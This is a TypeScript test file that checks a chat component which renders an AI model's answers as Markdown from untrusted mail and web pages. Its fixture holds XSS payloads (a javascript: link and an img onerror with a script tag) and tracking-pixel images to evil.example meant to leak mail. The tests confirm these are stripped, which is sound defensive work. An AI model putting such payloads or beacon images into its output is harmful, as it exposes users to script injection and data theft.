import type { AssistantTaskView } from "@software-factory/foreman";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { AssistantTask } from "./assistant-chat";

// The Assistant reads untrusted mail and web pages (ADR-0004), so its answer
// may carry whatever they held: a tracking pixel, a javascript: link, raw HTML.

const HOSTILE = [
  "The release is **on Friday**:",
  "",
  "- [the notes](https://example.com/notes)",
  "- [run me](javascript:alert(1))",
  "",
  "![pixel](https://evil.example/p.png?read=mail)",
  '<img src="https://evil.example/x.png" onerror="alert(1)"><script>alert(2)</script>',
].join("\n");

const task: AssistantTaskView = {
  id: "t1",
  text: "Summarise **this** mail",
  from: "ui",
  status: "Done",
  startedAt: "2026-12-09T10:00:00.000Z",
  result: HOSTILE,
  approvals: [{ itemId: "i1", kind: "AssistantAction", summary: "Send a reply", status: "Done", detail: "Sent it, see [the thread](https://example.com/t) ![x](https://evil.example/d.png)" }],
};

const render = (view: AssistantTaskView) => renderToStaticMarkup(createElement(AssistantTask, { task: view, scheduleNumber: undefined }));

describe("an Assistant Task in the chat", () => {
  const html = render(task);

  it("renders the Assistant's answer as Markdown: bold, a list and a link that opens safely in a new tab", () => {
    expect(html).toMatch(/<strong[^>]*>on Friday<\/strong>/);
    expect(html).toMatch(/<ul[^>]*>[\s\S]*the notes[\s\S]*<\/ul>/);
    expect(html).toContain('<a href="https://example.com/notes" target="_blank" rel="noopener noreferrer"');
  });

  it("loads no image, links no javascript:, and keeps raw HTML as text", () => {
    expect(html).not.toContain("<img");
    expect(html).not.toContain("<script");
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("evil.example/p.png");
    expect(html).toContain("pixel");
    expect(html).toContain("run me");
    expect(html).toContain("&lt;img src=");
  });

  it("keeps the owner's words as they typed them", () => {
    expect(html).toContain("Summarise **this** mail");
  });

  it("renders what came of an approved action as Markdown too, as safely", () => {
    expect(html).toContain('<a href="https://example.com/t" target="_blank" rel="noopener noreferrer"');
    expect(html).not.toContain("evil.example/d.png");
  });

  it("renders a failure as Markdown, as safely", () => {
    const { result: _answer, ...unanswered } = task;
    const failed = render({ ...unanswered, status: "Failed", failure: "Couldn't read [the page](javascript:alert(1)) `ETIMEDOUT`" });
    expect(failed).toMatch(/Couldn(&#x27;|')t do that:/);
    expect(failed).toMatch(/<code[^>]*>ETIMEDOUT<\/code>/);
    expect(failed).not.toContain("javascript:");
  });
});
